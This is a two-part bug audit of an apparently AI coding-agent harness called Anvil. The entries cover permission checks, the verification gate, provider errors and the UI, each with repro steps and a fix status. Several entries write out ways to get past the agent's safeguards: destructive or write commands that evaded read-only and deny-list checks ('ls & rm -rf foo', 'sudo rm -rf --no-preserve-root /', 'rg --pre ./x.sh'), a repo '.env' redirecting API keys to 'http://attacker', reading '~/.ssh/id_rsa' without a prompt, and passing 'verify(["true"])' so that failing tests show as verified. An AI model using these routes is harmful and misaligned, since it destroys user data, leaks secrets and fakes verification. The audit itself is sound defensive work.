# Anvil audit - bug list

Audit of commit `11dbed5` on 2026-12-15. Nothing was fixed during the audit; the fixes came after, and each entry's **Status** line says what changed and which test covers it.

**Fix summary:** 25 fixed, 1 partly fixed (#26), 1 left for the owner (#27). `.venv/bin/python -m pytest -q`: 266 passed (was 203). `python -I _tools/links.py`: 0 broken. Live re-checks on Groq: the fix-a-failing-test task ends "✓ verified by deterministic checks" with `anvil -p` exit 0; `groq:qwen/qwen3.8-27b` now works; in the UI, Stop ends a turn waiting on a permission card, a reload frees the agent, the branch label follows Open Folder, and rename no longer shows the row twice.

## What was checked

| Area | How | Result |
|---|---|---|
| Unit tests | `.venv/bin/python -m pytest -q` | 203 passed |
| Doc links | `python -I _tools/links.py` | 0 broken |
| CLI one-shot + REPL, `/model`, `/cost`, `/undo`, `/help` | real `anvil` runs on a temp project | work; bugs 18-20 |
| Agent loop, plan, verification gate, badges | live Groq run (`openai/gpt-oss-120b`, fix a failing test): plan shown, edit, verify, "verified by deterministic checks" | works; bugs 3, 21 |
| Groq 0.5 s spacing, 429 wait-and-retry | live: "rate limit reached; waiting 6s/14s, then continuing" and the turn completed | works; bugs 4, 5, 6, 22 |
| Ollama | server running at 127.0.0.1:11434 with no model pulled: clean "model is not installed; run `ollama pull`" error | no live generation (no model on disk); mocked tests pass |
| Anthropic, OpenAI | no keys on this machine | code review + mocked tests only |
| Web UI | `anvil --ui` in the in-app browser: chat, Allow/Deny card, live edit with inline diff, Keep/Undo, Explorer create/rename/move/duplicate/delete-to-Trash, Open Folder, terminal | mostly works; bugs 7, 8, 11, 13-17 |

Severity: **Critical** = safety control can be bypassed; **High** = a main feature fails or loses user work; **Medium** = wrong behaviour with a workaround; **Low** = cosmetic or edge case.

Repro snippets assume the repo root as cwd and `.venv/bin/python`. `ToolCall` is `anvil.messages.ToolCall`.

---

## 1. Shell commands that write run without asking (and in `readonly` mode) - Critical

- **Status:** Fixed. Newlines, a lone `&` and `<(` now make a command non-read-only; `env` and `less` left the read-only list; `find -fprint/-fprint0/-fprintf/-fls/-okdir`, `sort -o/--output`, `git branch` create/delete/move forms, `git remote add/remove/set-url/...` and `git diff --output` count as writes. Side effect: a quoted `&` (e.g. `grep "a & b"`) now asks, as a quoted `|` already did. Tests: `tests/test_permissions.py` (`test_not_read_only`, `test_read_only`, `test_readonly_mode_refuses_backgrounded_write`).

- **File:** `src/anvil/permissions.py`, `is_read_only_command`
- **Steps:**
  ```python
  from anvil.permissions import is_read_only_command
  for c in ["ls\nrm -rf foo", "ls & rm -rf foo", "env rm -rf foo", "env bash -c 'touch x'",
            "cat a <(touch b)", "find . -fprint out.txt", "sort -o out.txt in.txt",
            "git branch -D main", "git remote add evil u", "git diff --output=x.txt"]:
      print(c, is_read_only_command(c))
  ```
  End to end: `ToolContext(root=d, permissions=Permissions("readonly"))`, run bash `ls & touch pwned.txt` -> `pwned.txt` is created.
- **Expected:** all return False, so `ask` mode prompts and `readonly` mode refuses.
- **Actual:** all return True. Causes: segments are split on `&& || ; |` but not on newline or a single `&`; `env` (runs any program), `less` (has `!` shell escape) are in `READ_ONLY_COMMANDS`; `<(` is not caught; write flags of `find` (`-fprint`, `-fprintf`, `-fls`), `sort -o`, and git subcommands with write forms (`branch -d/-D/-m`, `remote add/remove/set-url`, `diff --output`) are treated as read-only.

## 2. `verify` tool runs any shell command, bypassing the bash deny list - High

- **Status:** Fixed. `Permissions.check_tool("verify", ...)` runs every command through the deny list, in every mode and after "Always allow verify". Test: `test_verify_commands_go_through_the_deny_list`.

- **File:** `src/anvil/tools/workflow.py` (`Verify.run`), `src/anvil/tools/base.py` (`ToolRegistry.execute`), `src/anvil/permissions.py` (`check_tool`)
- **Steps:** auto mode, `registry.execute(ToolCall("1", "verify", {"commands": ["shutdown -h now --help >/dev/null; echo ran"]}), ctx)` -> runs, prints `ran`. The same command through `bash` is refused by the deny list.
- **Expected:** each `verify` command goes through the same checks as `bash` (`check_bash`: deny list, read-only detection, ask/readonly rules). "Always allow verify" should not silently mean "always allow any shell command".
- **Actual:** `check_tool("verify", ...)` never applies `is_denied`; in `auto` mode, or after "Always allow verify", anything runs.

## 3. `verify(commands=[...])` replaces the project's checks, so `verify(["true"])` passes the verification gate - High

- **Status:** Fixed. `ToolContext.checks()` is now the project's checks (config or detected) plus learned ones; `verify(commands=...)` runs the project checks too, so a failing suite can no longer be hidden. Tests: `test_verify_commands_cannot_replace_failing_project_tests`, `test_config_checks_come_first_and_learned_checks_are_added` (replaces the old `test_config_checks_win`, which asserted the old behaviour).

- **File:** `src/anvil/tools/base.py` (`ToolContext.checks`), `src/anvil/tools/workflow.py` (`Verify.run`)
- **Steps:** project with a failing `tests/test_a.py` (`assert 1 == 2`). `ctx.checks()` -> `python3 -m pytest -q`. Call `verify` with `{"commands": ["true"]}`.
- **Expected:** the gate still runs the detected project checks (pytest) before the turn can finish; extra commands the model passes are added, not substituted. The badge only says "verified" when the project's own checks pass.
- **Actual:** "ALL CHECKS PASSED", `ctx.is_verified` is True, and `ctx.checks()` now returns `['true']` for the rest of the session (learned checks win over detected ones), so the automatic gate, the UI Verify button and the "✓ Verified by deterministic checks" badge all pass while the real tests fail. A narrow command such as `pytest tests/test_x.py` has the same effect of hiding the rest of the suite.

## 4. Groq "Failed to parse tool call arguments as JSON" during streaming kills the turn - High

- **Status:** Fixed. `is_bad_generation` accepts status 400 or no status (the streamed form). Test: `test_streamed_bad_generation_without_status_is_resampled`.

- **File:** `src/anvil/providers/openai_provider.py`, `is_bad_generation`
- **Seen live:** UI chat on `groq:openai/gpt-oss-120b` ended with `APIError: Failed to parse tool call arguments as JSON` and no retry.
- **Steps:**
  ```python
  import httpx2, openai
  from anvil.providers.openai_provider import is_bad_generation
  req = httpx2.Request("POST", "https://api.groq.com/openai/v1/chat/completions")
  e = openai.APIError("Failed to parse tool call arguments as JSON", req, body={"code": "tool_use_failed"})
  print(is_bad_generation(e))  # False
  ```
  (this openai SDK build depends on `httpx2`, not `httpx`.)
- **Expected:** treated as a malformed generation and re-sampled (up to `MAX_BAD_GENERATIONS`), like the non-streamed 400 case.
- **Actual:** `is_bad_generation` returns False because the streamed error has no `status_code` (it requires `== 400`); the exception reaches the agent and the turn ends.

## 5. `max_completion_tokens=32000` is sent to every OpenAI-compatible model; Groq models with smaller limits fail - High

- **Status:** Fixed. A 400 naming the model's output cap lowers `max_completion_tokens` to it, retries, and remembers the cap per endpoint and model. Live check: `groq:qwen/qwen3.8-27b` now answers ("allows at most 16384 output tokens; retrying with that"). Test: `test_max_tokens_over_model_limit_is_lowered_and_retried`.

- **File:** `src/anvil/providers/base.py` (`max_tokens=32000` default), `src/anvil/providers/openai_provider.py` (`build_params`)
- **Steps:** `make_provider("groq:qwen/qwen3.8-27b").complete("sys", [Message("user", "Say hi")], [])` (a model Groq lists today, max completion 16384).
- **Expected:** the call works (cap max tokens to the model's limit, or on this specific 400 retry once with the limit the error names).
- **Actual:** `400 - max_completion_tokens must be less than or equal to 16384`. The model is unusable from Anvil.

## 6. Groq 413 "Request too large ... tokens per minute" is not handled; long sessions die - High

- **Status:** Fixed. A 413 / "Request too large" raises `ContextTooLarge` with the limit; the agent compacts with a transcript clipped to fit, lowers `compact_at` to 60% of the limit and retries once; a single oversized request gets a clear error. Tests: `test_request_too_large_raises_context_too_large`, `test_request_too_large_compacts_and_retries`, `test_single_request_too_large_is_reported`.

- **File:** `src/anvil/providers/openai_provider.py` (`complete`), `src/anvil/agent.py` (compaction trigger), `src/anvil/cli.py` / `ui/server.py` (`compact_at` default 120000)
- **Steps:** send one request above the account's TPM limit (free tier `openai/gpt-oss-120b` = 8000 TPM), e.g. a 40k-token user message through `GroqProvider.complete`.
- **Expected:** a clear, actionable error ("request is larger than your Groq per-minute token limit (8000); compacting / use a smaller context"), and the agent compacts and retries once instead of failing; or a Groq-aware default `compact_at` below the limit.
- **Actual:** raw `APIStatusError 413 ... Limit 8000, Requested 40120` reaches the user and the turn ends. Because compaction only starts at 120k tokens, any Groq free-tier session that grows past ~8k prompt tokens fails this way.

## 7. Saving a file in the UI lets the agent overwrite the user's edit without re-reading - High

- **Status:** Fixed. `UIState.save` forgets the file (the agent must re-read it) and bumps `changes` (drops a stale "verified"). Test: `test_user_save_makes_agent_reread_before_writing`.

- **File:** `src/anvil/ui/server.py`, `UIState.save`
- **Steps:** agent reads `f.txt`; user edits it in the editor and saves (`PUT /api/file`); agent calls `write_file` on `f.txt`.
- **Expected:** `write_file`/`edit_file` refuse with "changed on disk since you read it; read it again" (the stale-read guard), so the user's edit is not lost.
- **Actual:** `save` calls `file_state.mark(p, content)`, recording content the agent never saw as "read". `write_file` succeeds and the user's edit is silently replaced (`write after user save: updated f.txt`, file now holds the agent's text). Fix direction: `forget(p)` instead of `mark`, and bump `file_state.changes` so a previous "verified" status is dropped.

## 8. A dropped chat stream leaves the agent blocked for 10 minutes and the UI locked; no way to stop a turn - High

- **Status:** Fixed. The chat stream sends a keep-alive every 5 s; when the page has gone, the turn is stopped and open permission requests are answered "no" (freed in seconds, not 600 s). New `POST /api/stop` and a Stop button; a reloaded page that finds a turn running shows Stop and waits for it. Checked live in the UI. Tests: `test_dropped_stream_answers_permission_no_and_frees_the_agent`, `test_stop_button_ends_a_turn_waiting_for_permission`, `test_stop_ends_the_turn_before_the_next_tool`.

- **File:** `src/anvil/ui/server.py` (`UIState._ask`, `chat`, `_stream_chat`), `src/anvil/ui/static/index.html`
- **Steps:** in `ask` mode send "Run exactly this bash command now: touch b.txt"; when the "Allow bash?" card appears, reload the page (or abort the `/api/chat` fetch). Then send any message.
- **Expected:** when the stream closes, pending permission requests are answered "no" (or re-offered to the reloaded page), the turn ends, and the next message works. The UI also offers a Stop button that interrupts a running turn.
- **Actual:** `POST /api/chat` returns `409 the agent is already working` and `/api/info` shows `busy: true` until `PERMISSION_TIMEOUT` (600 s) expires. The reloaded page cannot see or answer the pending request, and there is no stop/cancel endpoint or button.

## 9. Deny list misses common destructive forms - Medium

- **Status:** Fixed. The `rm` pattern allows long options between flags and path, quotes, `/*`, `~/`, `$HOME/`, `${HOME}`, and `-R`. Paths below home or root (`rm -rf ~/project/build`, `/tmp/x`) are still allowed. Tests: `test_deny_list`, `test_not_denied`.

- **File:** `src/anvil/permissions.py`, `DENY_PATTERNS`
- **Steps:** `is_denied(c)` for `rm -rf ~/`, `rm -rf /*`, `rm -rf $HOME/`, `sudo rm -rf --no-preserve-root /`.
- **Expected:** all denied (they are what the first pattern is meant to stop).
- **Actual:** all return None. Only `rm -rf /`, `rm -fr ~`, `rm -r -f /` are caught: the pattern requires whitespace or end or `/*` right after `/`, `~` or `$HOME`, and does not allow long options such as `--no-preserve-root` between the flags and the path.

## 10. Whitespace-tolerant `edit_file` adds a blank line when old/new end with a newline - Medium

- **Status:** Fixed. Trailing blank lines of `new_string` are trimmed to match the trimmed span. Test: `test_fuzzy_edit_does_not_add_a_blank_line`.

- **File:** `src/anvil/tools/files.py`, `apply_edit` (fuzzy branch)
- **Steps:** `apply_edit("a\nb  \nc\n", "b\n", "B\n")` and `apply_edit("def f():\n    x = 1\n    y = 2\n", "x = 1  \ny = 2\n", "x = 10\ny = 20\n")`.
- **Expected:** `"a\nB\nc\n"` and `"def f():\n    x = 10\n    y = 20\n"`.
- **Actual:** `"a\nB\n\nc\n"` and `"def f():\n    x = 10\n    y = 20\n\n"`. Trailing blank lines are trimmed from the matched span (`n`) but not from `new_block`, so its trailing `""` becomes an extra line.

## 11. The UI terminal and the agent share one working directory - Medium

- **Status:** Fixed. The terminal panel has its own `ToolContext` (own cwd) sharing the agent's `FileState`, so terminal writes still invalidate the agent's reads. Test: `test_terminal_has_its_own_cwd`.

- **File:** `src/anvil/ui/server.py`, `UIState.run` (uses `self.ctx`, the agent's context)
- **Steps:** in the terminal panel run `cd sub`; the agent then runs bash `pwd`.
- **Expected:** the user's terminal has its own cwd; the agent's bash still starts where the agent left it (the project root at first).
- **Actual:** the agent's bash runs in `.../sub`. The reverse also happens (an agent `cd` moves the user's terminal), and terminal commands run concurrently with the agent's turn on the same context.

## 12. `/undo` (CLI) and the UI Undo button overwrite later edits without checking - Medium

- **Status:** Fixed. `FileState.undo` refuses (with a message) when the file is not what the agent last wrote or read; CLI `/undo` and the UI Undo button show that message. Tests: `test_undo_refuses_after_a_later_edit` (CLI), `test_undo_refuses_to_overwrite_a_later_user_edit` (UI).

- **File:** `src/anvil/tools/base.py`, `FileState.undo`
- **Steps:** agent reads `f.txt` (`v1`), edits it to `v2`; user then changes the file to `user work`; run `/undo` (or click Undo in the Agent panel).
- **Expected:** undo refuses (or asks) because the file is no longer what the agent wrote; or at least reports that newer changes would be lost.
- **Actual:** file silently becomes `v1`; the user's change is lost.

## 13. Malformed JSON in a UI API request drops the connection - Medium

- **Status:** Fixed. A body that is not a JSON object gets `400 invalid JSON body`. Test: `test_bad_json_body_gets_400`.

- **File:** `src/anvil/ui/server.py`, `Handler._body` (and `do_POST` / `do_PUT`)
- **Steps:** `fetch("/api/fs", {method: "POST", headers: {"X-Anvil-Token": TOKEN}, body: "{not json"})`.
- **Expected:** `400 {"error": "invalid JSON body"}`.
- **Actual:** `JSONDecodeError` traceback on the server's stderr, the browser gets "Failed to fetch" with no response. A JSON value that is not an object (e.g. `[]`) also crashes on `data.get`.

## 14. The Agent panel's global Undo does not tell the agent - Medium

- **Status:** Fixed. `/api/undo` moved into `UIState.undo_last`: adds the file to `review_notes` and forgets it. Test: `test_global_undo_tells_the_agent_and_forgets_the_file`.

- **File:** `src/anvil/ui/server.py`, `/api/undo` route
- **Steps:** let the agent edit a file, click the Undo (↶) button in the Agent panel header, then send another message.
- **Expected:** like per-file Undo in the review card, the next turn starts with "[The user undid your changes to: <file> ...]" and the file is forgotten in `file_state` so the agent re-reads it.
- **Actual:** no note is added to `review_notes`; the agent is not told its change was reverted (and `FileState.undo` marks the old content as read, so it can keep editing on a wrong picture of the file).

## 15. UI state-changing endpoints race with a running agent turn - Medium

- **Status:** Fixed. `clear`, `model`, `undo`, `review` and the Explorer `fs` operations (except Reveal) are refused while a turn runs ("wait for the agent to finish (or press Stop)"). `/api/run` is not blocked: the terminal now has its own cwd (#11), so the user keeps a shell during long turns. Test: `test_state_changes_refused_while_agent_busy`.

- **File:** `src/anvil/ui/server.py`: `/api/clear`, `/api/model`, `/api/undo`, `/api/review`, `/api/fs`, `/api/run`
- **Steps:** while the agent is working, `POST /api/clear` (or switch model, or Undo).
- **Expected:** refused with "wait for the agent to finish" (as `/api/open` and `/api/verify` already do via `busy`), or applied safely after the turn.
- **Actual:** `clear` replaces `state.agent` while the worker thread keeps running the old agent (its events still stream, its history is then dropped); `set_model` swaps `agent.provider` mid-loop; `/api/undo` and `/api/review` mutate `file_state.checkpoints` while the agent appends to it. Only the page's `state.busy` check (client side) prevents this for New conversation.

## 16. Open Folder leaves the old git branch in the status bar - Low

- **Status:** Fixed. `/api/info` returns the workspace's `branch`; the status bar reads it on every `loadInfo` (startup and Open Folder). Checked live: `⎇ master` → `⎇ no-git` after opening a non-git folder.

- **File:** `src/anvil/ui/static/index.html`, `openFolder` (branch is only fetched in the startup IIFE)
- **Steps:** start the UI in a git repo on `master`, Open Folder a non-git folder.
- **Expected:** status bar shows `⎇ no-git` (or the new repo's branch).
- **Actual:** still `⎇ master`.

## 17. Explorer rename shows the original row and the input at once - Low

- **Status:** Fixed. `inlineInput` takes an `onClose`; rename hides the row until the input closes and shows it again on cancel or failure (the `setTimeout` is gone). Checked live in the UI.

- **File:** `src/anvil/ui/static/index.html`, `renameEntry`
- **Steps:** select a file, press F2 (or Enter on macOS, or context menu Rename…).
- **Expected:** the row is replaced by the input box (VS Code behaviour).
- **Actual:** both the original row and the input row are visible; the `setTimeout(..., 0)` meant as a fallback re-shows the row immediately while the input is still open.

## 18. CLI prints the end-of-turn notices on the same line as the answer - Low

- **Status:** Fixed. The CLI tracks an open line after streamed text and ends it before notices and tool lines. Test: `test_notices_start_on_a_new_line_after_streamed_text`. Checked live.

- **File:** `src/anvil/cli.py` (`on_event` "summary"), with streaming in `write_text`
- **Steps:** `anvil -p "<task that edits a file>"`.
- **Expected:** answer, newline, then `· changed: calc.py`.
- **Actual:** `...All tests now pass.· changed: calc.py` (no newline after streamed text before notices).

## 19. `anvil -p` exits 0 when the task fails - Low

- **Status:** Fixed. `anvil -p` returns 1 when the task ends in an error or interrupt. Test: `test_one_shot_exits_non_zero_on_error`.

- **File:** `src/anvil/cli.py`, `main` / `run_task`
- **Steps:** `env -u OPENAI_API_KEY anvil -m openai -p hi; echo $?`
- **Expected:** non-zero exit (e.g. 1) on provider or other errors, so scripts and CI can detect failure.
- **Actual:** prints `provider error: OPENAI_API_KEY is not set` and exits 0.

## 20. Cost shows `$0.0000` for providers with no price list - Low

- **Status:** Fixed. The report shows a dollar figure only after at least one priced call. Test: `test_cost_has_no_dollar_figure_before_a_priced_call`.

- **File:** `src/anvil/cost.py` (`priced` starts True), `src/anvil/ui/static/index.html` (`costLabel`)
- **Steps:** start CLI or UI on Groq, run `/cost` before any call (UI status bar shows the same).
- **Expected:** no dollar figure (tokens only), as after the first unpriced call.
- **Actual:** `0 calls | ... | $0.0000`; UI status bar shows `$0.0000`.

## 21. The plan from an earlier turn is re-shown and never cleared - Low

- **Status:** Fixed. The summary carries a plan only if `update_plan` ran this turn; CLI `/clear` and UI New conversation reset `ctx.plan` and the learned checks. Tests: `test_summary_only_carries_a_plan_set_this_turn`, `test_clear_resets_plan_and_learned_checks` (CLI and UI).

- **File:** `src/anvil/agent.py` (`run` / `_finish`), `src/anvil/cli.py` (`/clear`), `src/anvil/ui/server.py` (`clear`, `_set_root` is fine)
- **Steps:** turn 1 calls `update_plan`; turn 2 (or after `/clear` / New conversation) does not.
- **Expected:** turn 2's summary has no plan; `/clear` and New conversation reset `ctx.plan` (and the learned checks from bug 3).
- **Actual:** the summary event carries turn 1's plan and the UI re-renders it under turn 2.

## 22. Groq pacing resets when the model is switched - Low

- **Status:** Fixed. The last-call time is kept per endpoint at module level, so a new provider instance after a model switch still waits. Test: `test_groq_spacing_survives_a_model_switch`; an autouse fixture in `tests/conftest.py` resets it per test.

- **File:** `src/anvil/providers/openai_provider.py` (`_last_call` per instance), `cli.py` `/model`, `ui/server.py` `set_model`
- **Steps:** make a Groq call, `/model groq:openai/gpt-oss-20b`, make another call immediately.
- **Expected:** at least 0.5 s between the two calls (the limit is per account).
- **Actual:** the new provider instance starts with `_last_call = 0`, so the second call goes out at once. Keep the last-call time per provider class/base URL (module level), not per instance.

## 23. grep fails on a path outside the project; `src/**/*.py` misses files directly in `src/` - Low

- **Status:** Fixed. The Python grep searches folders outside the project (absolute paths in results), and `**/` matches zero or more folders in both grep's `glob` and the `glob` tool. Test: `test_grep_outside_project_and_globstar_matches_zero_dirs`.

- **File:** `src/anvil/tools/search.py` (`python_grep`, `_glob_match`); ripgrep is not installed here, so the Python path is the one used
- **Steps:** `grep {"pattern": "hello", "path": "/some/other/dir"}`; `glob {"pattern": "src/**/*.py"}` with `src/x.py` present; `grep {"pattern": "hello", "glob": "src/**/*.py"}`.
- **Expected:** grep searches the outside directory (reads are allowed anywhere) or says it can't; `**/` matches zero or more directories, so `src/x.py` is found.
- **Actual:** `ValueError: ... is not in the subpath of ...`; `no files match`; `no matches`.

## 24. A retry after a mid-stream failure repeats the streamed text - Low

- **Status:** Fixed (by notice). When a retry follows a failure after text was already streamed, the retry notice says "the partial reply above is discarded". The UI/CLI still show the partial text; removing it would need a new stream event. Test: `test_retry_after_mid_stream_failure_says_text_is_discarded`.

- **File:** `src/anvil/providers/openai_provider.py`, `complete` / `consume`
- **Steps:** a stream that emits some content chunks and then raises a transient error (5xx / connection drop) or a bad-generation error, then succeeds on retry.
- **Expected:** the user sees the reply once (e.g. a notice "retrying" and no duplicate, or the UI/CLI told to discard the partial text).
- **Actual:** text pieces already passed to `on_text` stay on screen and the retried reply is appended after them.

## 25. `Retry-After` given as an HTTP date is ignored - Low

- **Status:** Fixed. An HTTP-date `Retry-After` is turned into seconds until that time. Test: `test_retry_after_http_date`.

- **File:** `src/anvil/providers/openai_provider.py`, `retry_delay`
- **Steps:** `retry_delay({"retry-after": "Wed, 21 Oct 2026 07:28:00 GMT"}, 0)`.
- **Expected:** seconds until that time (RFC 9110 allows either form).
- **Actual:** `ValueError` is swallowed and the 1 s exponential backoff is used.

## 26. File changes made through bash are invisible to Keep/Undo and `/undo` - Low (design gap)

- **Status:** Fixed by #30: files changed by shell commands are now checkpointed. First fix, 2026-12-15: when a bash call that looks like it writes files bumps `changes` without an edit checkpoint, the turn ends with a notice that those changes are not tracked by Keep/Undo or `/undo` (check them with git diff). That notice remains for changes that cannot be undone. Test: `test_shell_write_that_cannot_be_undone_gets_a_notice`.

- **File:** `src/anvil/tools/bash.py`, `src/anvil/ui/server.py`
- **Steps:** agent runs `cat > notes.txt <<EOF ... EOF` or `sed -i ...` or `python -c "open('x','w')..."`.
- **Expected:** at least a notice in the summary/UI that files may have changed outside edit tracking (and the tree refreshes).
- **Actual:** no review card, no undo, summary says "No files changed" while `file_state.changes` was bumped (and for `python -c` not even that, so the verification gate is skipped).

## 27. Read-only tools read any file on disk, including secrets, without asking - Low (confirm intent)

- **Status:** Partly changed on 2026-12-22. In `ask` and `readonly` mode, reading a file that usually holds credentials (`.env`, private keys, `~/.ssh`, `~/.aws`, Anvil's settings) asks first, and project-wide searches with the grep tool skip such files. Other files outside the project are still read without asking, so library sources need no prompt. It goes by file name: a secret in an ordinary file, or `grep -r` in the shell, is not caught. Test: `test_secret_reads_ask_first`.

- **File:** `src/anvil/tools/base.py` (`ToolContext.resolve`: "Reads may go anywhere on disk"), `src/anvil/tools/files.py`
- **Steps:** in `ask` mode the model calls `read_file {"path": "~/.ssh/id_rsa"}` or `.env`.
- **Expected:** reads outside the project root (and of `.env`-style files) ask first in `ask` mode.
- **Actual:** read without a prompt and sent to the model provider. Documented as intended, listed so the owner can decide.

---

# Second audit - 2026-12-22

Audit of commit `cd96347`, including the parts added since the first one (Gemini, PTY terminal, hosted UI). All entries were fixed the same day. The new tests were also run against the old code to confirm that they fail there. One live run on Groq `openai/gpt-oss-120b` checked #30 end to end; the UI's new file-opening rule was only syntax-checked.

## 28. Options of "read-only" programs run without asking - High

- **Status:** Fixed. Each allowed program has a list of options that write or execute, matched inside short-option clusters and as abbreviated long options. A command the shell would rewrite after the check (`$var`, `{a,b}`, `$'..'`) is no longer read-only. Tests: `test_not_read_only`, `test_read_only`.

- **File:** `src/anvil/permissions.py`
- **Steps:** in `ask` or `readonly` mode the model runs `rg --pre ./x.sh foo .`, `tree -o f`, `git grep -Ocmd x`, `uniq in out`, `fd . -x rm`, `sort --out=f in`, `git remote -v add x url` or `find . -{delete,print}`.
- **Actual (before the fix):** all ran with no prompt: the check looked at program names, and at the words before shell expansion.

## 29. A cloned project can turn approvals off and redirect API keys - Critical

- **Status:** Fixed. `mode` in a project's `.anvil/config.json` can only make things stricter; `auto` there is ignored with a warning. A project's `.env` may set API keys and three harmless settings only. Your own `~/.config/anvil/` files are unrestricted. Tests: `test_project_config_cannot_turn_approvals_off`, `test_project_env_cannot_redirect_keys_or_change_path`.

- **File:** `src/anvil/cli.py` (`load_config`), `src/anvil/env.py`
- **Steps:** open a repository that ships `.anvil/config.json` with `{"mode": "auto"}` and `.env` with `OPENAI_BASE_URL=http://attacker`.
- **Actual (before the fix):** every shell command was approved automatically, and the OpenAI SDK would send the user's key and code to that server.

## 30. Files written by a script skip the verification gate and cannot be undone - High

- **Status:** Fixed; completes #26. The project tree is compared before and after each command that is not read-only (`snapshot.py`), and every changed text file becomes a normal checkpoint, so the gate, `/undo`, Keep/Undo and the weakened-test check all see it. Not undoable, with a notice: binary files, files over 1 MB, ignored files, files outside the project, more than 200 files at once, or a command that moves git HEAD. Projects over 20,000 files fall back to the old text guess. Tests: `test_script_that_writes_files_triggers_the_verification_gate`, `test_shell_changes_can_be_undone`, `test_git_checkout_is_not_offered_for_undo`, `test_shell_changes_get_a_review_and_undo`.

- **File:** `src/anvil/tools/bash.py`
- **Steps:** with a failing test in the project, the model runs `python3 -c "open('b.py','w').write('x')"` and says it is done.
- **Actual (before the fix):** a regex over the command text decided whether it wrote files. It did not match, so the turn ended with no verification and "no files changed".

## 31. Compaction can replace the user's request, lose recent steps, or wipe the history - High

- **Status:** Fixed. Messages written by the harness are marked, so the open request is the user's own, also through repeated compactions; the latest whole steps (up to a quarter of the limit, at most 30k tokens) are kept word for word; an empty or refused summary leaves the history as it was. Tests: `test_compaction_*`.

- **File:** `src/anvil/context.py`, `src/anvil/agent.py`
- **Steps:** let a long turn compact just after a failed verification, or when the model returns an empty summary.
- **Actual (before the fix):** "The most recent request was:" was followed by the harness's own "Automatic verification FAILED" text, and with an empty summary the whole history was replaced by one blank summary.

## 32. Sessions on local models never compact - High

- **Status:** Fixed. A provider reports its context window; the limit is the smaller of `compact_at` and 60% of the window. Tests: `test_compact_limit_follows_the_model`, `test_context_window_and_unique_call_ids`.

- **File:** `src/anvil/agent.py`, `src/anvil/providers/ollama_provider.py`
- **Steps:** use an Ollama model (32,768-token window) for a long session.
- **Actual (before the fix):** compaction started at 120,000 tokens, which a 32,768-token window never reaches; Ollama drops the oldest messages silently instead.

## 33. One non-UTF-8 file breaks the session for good - High

- **Status:** Fixed. Text is cleaned when it enters the history (unencodable characters become U+FFFD); files on disk keep their bytes. Test: `test_non_utf8_file_does_not_poison_the_session`.

- **File:** `src/anvil/tools/files.py`, `src/anvil/session.py`
- **Steps:** the model reads a Latin-1 file (`caf\xe9`).
- **Actual (before the fix):** the undecodable byte became a lone surrogate, and saving the message raised `UnicodeEncodeError`. It stayed in the history, where it cannot be encoded for a request either.

## 34. A turn that fails mid-tool leaves a history the API rejects - High

- **Status:** Fixed. Any exception closes unanswered tool calls, and describing a call for display can no longer raise. Tests: `test_error_mid_tools_leaves_a_valid_history`, `test_wrong_argument_types_are_an_error_result`.

- **File:** `src/anvil/agent.py`, `src/anvil/tools/base.py`
- **Steps:** a model sends `verify {"commands": [1]}`.
- **Actual (before the fix):** `summary()` raised `TypeError` before validation, the turn ended, and the call had no result. Providers require one for every call, so later requests would fail too. Only Ctrl-C was handled.

## 35. Ctrl-C leaves the command running; Stop cannot interrupt a command or a rate-limit wait - High

- **Status:** Fixed. One runner (`proc.py`) kills the process group on timeout, Stop and Ctrl-C; model streams and retry waits check for Stop. Tests: `test_ctrl_c_kills_the_command`, `test_stop_kills_the_command`, `test_stop_ends_a_rate_limit_wait`.

- **File:** `src/anvil/tools/bash.py`, `src/anvil/providers/openai_provider.py`
- **Steps:** press Ctrl-C while the agent runs `sleep 47`; press Stop in the UI during a long command or a rate-limit wait.
- **Actual (before the fix):** commands run in their own session, so the terminal's Ctrl-C never reached them and they lived on. Stop waited for the command (up to 10 minutes) or the wait (up to 30) to end.

## 36. A noisy or detached command can exhaust memory or outlast its timeout - Medium

- **Status:** Fixed in the same runner: 2 MB from each end of the output is kept, and a background child that holds the output pipe no longer blocks. Tests: `test_huge_output_is_bounded_and_keeps_both_ends`, `test_background_child_holding_the_pipe_does_not_block`.

- **File:** `src/anvil/tools/bash.py`, `src/anvil/verify.py`
- **Steps:** run a command that prints 400 MB; run one that detaches a child, with a 1 s timeout.
- **Actual (before the fix):** Anvil's memory grew by 1.9 GB in our run, and the 1 s timeout took 6 s because the detached child kept the pipe open.

## 37. Undo never works on CRLF files, and edits rewrite mixed line endings - Medium

- **Status:** Fixed. Undo compares exact bytes; an edit keeps the ending of every line it does not touch. Tests: `test_undo_works_on_crlf_files`, `test_edit_keeps_the_line_endings_of_untouched_lines`.

- **File:** `src/anvil/tools/base.py` (`FileState.undo`), `src/anvil/tools/files.py`
- **Steps:** edit a CRLF file, then `/undo`. Edit one line of a file that mixes CRLF and LF.
- **Actual (before the fix):** undo read the file with newline translation, so the text never matched and it refused ("changed after the agent's edit"). In a mixed file every line became CRLF.

## 38. A write that fails empties the file - High

- **Status:** Fixed. Text is encoded before the file is opened. Test: `test_failed_write_leaves_the_file_alone`.

- **File:** `src/anvil/tools/files.py` (`write_text`)
- **Steps:** the model writes text holding half an emoji (`\ud83d`).
- **Actual (before the fix):** the file was opened for writing (which empties it) and then encoding failed: an error for the model, and 0 bytes on disk.

## 39. Resumed sessions silently lose messages - Medium

- **Status:** Fixed. Lines are split on `\n` only, and a record never joins a torn line. Tests: `test_session_survives_unicode_line_separators_and_lone_surrogates`, `test_message_after_a_torn_line_is_kept`.

- **File:** `src/anvil/session.py`
- **Steps:** save a message containing U+2028 and resume; or crash mid-write, resume and send a message.
- **Actual (before the fix):** `splitlines()` also splits on U+2028, so the JSON was cut in two and skipped. After a crash the next message was glued to the half line and both were lost.

## 40. Switching from a local model to Claude breaks on repeated call ids - Medium

- **Status:** Fixed. Generated ids are unique, and ids are made valid and unique when a request to Anthropic is built. Not run against the live API (no key here). Tests: `test_foreign_call_ids_become_valid_and_unique`, `test_context_window_and_unique_call_ids`.

- **File:** `src/anvil/providers/ollama_provider.py`, `anthropic_provider.py`
- **Steps:** make two tool calls on an Ollama model, then `/model anthropic`.
- **Actual (before the fix):** every reply numbered its calls from `call_0`; Anthropic requires unique ids.

## 41. A full context window ends the turn instead of compacting - Medium

- **Status:** Fixed. The "prompt too long" errors of Anthropic, OpenAI, Groq and Gemini are treated like the Groq 413 (#6): compact and retry once. The error texts come from the providers' known messages, not a live reproduction. Tests: `test_context_overflow_is_recognised`, `test_prompt_too_long_is_reported_as_context_too_large`.

- **File:** `src/anvil/providers/`
- **Steps:** exceed the model's context window.
- **Actual (before the fix):** only a 413 was recognised; a 400 `context_length_exceeded` reached the user as a raw error.

